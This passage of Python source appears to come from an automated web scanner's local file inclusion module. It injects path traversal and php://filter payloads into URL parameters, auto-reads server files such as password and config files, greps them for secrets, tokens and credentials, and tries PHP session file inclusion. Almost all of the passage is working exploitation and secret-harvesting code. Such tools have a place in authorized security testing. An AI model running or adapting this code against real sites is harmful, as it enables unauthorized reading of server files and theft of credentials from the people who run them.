                test_url = self._inject_param(url, param, params, payload)
                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=False,
                ) as resp:
                    if resp.status >= 400:
                        continue
                    raw = await resp.content.read(200_000)
                    body = raw.decode('utf-8', errors='replace')

                # Check if we actually got file content
                if abs(len(body) - baseline_len) < 100:
                    continue  # Likely same as baseline — file not found

                # For php://filter, decode base64
                if prefix.startswith("php://filter"):
                    b64_match = re.search(r'([A-Za-z0-9+/]{30,}={0,2})', body)
                    if b64_match:
                        try:
                            body = base64.b64decode(b64_match.group(1)).decode('utf-8', errors='replace')
                        except Exception:
                            continue

                # Validate content (not just an error page)
                if len(body) > 50 and body != lfi_result.evidence:
                    # Quick sanity: check for file-like content
                    file_like = any([
                        re.search(r'root:.*:0:0:', body),
                        re.search(r'\[fonts\]', body, re.I),
                        re.search(r'PATH=|HOME=|DB_|APP_|SECRET_', body),
                        re.search(r'<?php|<?xml|#!/', body),
                        re.search(r'127\.0\.0\.1.*localhost', body),
                        re.search(r'RewriteEngine|AuthType', body, re.I),
                        re.search(r'password|secret|key|token|credential', body, re.I),
                        len(body.strip().split('\n')) > 2,
                    ])
                    if file_like:
                        extracted[target_file] = body[:5000]
                        logger.info(f"[LFI] Auto-read: {target_file} ({len(body)} bytes)")

            except Exception as e:
                logger.debug(f"[LFI] Auto-read error for {target_file}: {e}")
                continue

            await asyncio.sleep(0.05)

        # Extract secrets from all read files
        if extracted:
            all_secrets = []
            for fpath, content in extracted.items():
                for pattern, secret_type in self._SECRET_PATTERNS:
                    for m in pattern.finditer(content):
                        secret_str = f"{secret_type}({fpath}): {m.group()[:80]}"
                        all_secrets.append(secret_str)
            if all_secrets:
                lfi_result.evidence += f" | Secrets: {'; '.join(all_secrets[:10])}"
                logger.info(f"[LFI] Extracted {len(all_secrets)} secrets from {len(extracted)} files")

        return extracted

    # ──────────────────────────────────────────────────────────
    # v7.4: PHP session file inclusion
    # ──────────────────────────────────────────────────────────

    async def _test_session_inclusion(
        self, url: str, param: str, params: Dict,
        session: aiohttp.ClientSession, baseline_len: int,
    ) -> Optional[LFIResult]:
        """Test PHP session file inclusion (/tmp/sess_<PHPSESSID>)."""
        # First, get a session ID from cookies
        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                cookies = resp.cookies
                phpsessid = None
                for name, cookie in cookies.items():
                    if name.upper() == 'PHPSESSID':
                        phpsessid = cookie.value
                        break
                if not phpsessid:
                    return None
        except Exception:
            return None

        # Try to include the session file
        session_paths = [
            f"/tmp/sess_{phpsessid}",
            f"/var/lib/php/sessions/sess_{phpsessid}",
            f"/var/lib/php5/sessions/sess_{phpsessid}",
            f"/var/lib/php/sess_{phpsessid}",
        ]

        for sess_path in session_paths:
            payload = "../" * 8 + sess_path.lstrip('/')
            result = await self._test_payload(
                url, param, params, payload, "/etc/hosts",
                "session_include", session, baseline_len,
            )
            if result:
                result.lfi_type = "session_include"
                result.evidence = f"PHP session file readable: {sess_path}"
                result.file_read = sess_path
                result.severity = "critical"
                return result

        return None

    # ──────────────────────────────────────────────────────────
    # Utility
    # ──────────────────────────────────────────────────────────

    def _inject_param(self, url: str, param: str, params: Dict, value: str) -> str:
        """Build URL with modified parameter value."""
        parsed = urlparse(url)
        new_params = {}
        for k, v in params.items():
            if k == param:
                new_params[k] = value
            else:
                new_params[k] = v[0] if isinstance(v, list) else v
        new_query = urlencode(new_params, doseq=False)
        return urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                          parsed.params, new_query, parsed.fragment))
